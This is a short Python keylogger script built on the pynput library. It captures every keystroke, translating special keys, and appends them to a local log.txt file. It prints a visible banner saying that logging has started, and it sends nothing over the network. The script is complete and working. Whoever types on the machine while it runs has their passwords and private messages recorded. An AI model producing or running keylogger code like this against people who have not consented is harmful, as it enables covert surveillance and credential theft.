import pynput.keyboard

# The file where your keystrokes will be saved
log_file = "log.txt"

def on_press(key):
    try:
        # Get the character of the key
        current_key = str(key.char)
    except AttributeError:
        # Handle special keys
        if key == key.space:
            current_key = " "
        elif key == key.enter:
            current_key = "\n"
        else:
            current_key = " [" + str(key) + "] "
    
    # Save to the file immediately
    with open(log_file, "a") as f:
        f.write(current_key)

print("--- KEYLOGGER STARTED ---")
print("All typing is being saved to log.txt")
print("Press Ctrl+C in this window to stop.")

with pynput.keyboard.Listener(on_press=on_press) as listener:
    listener.join()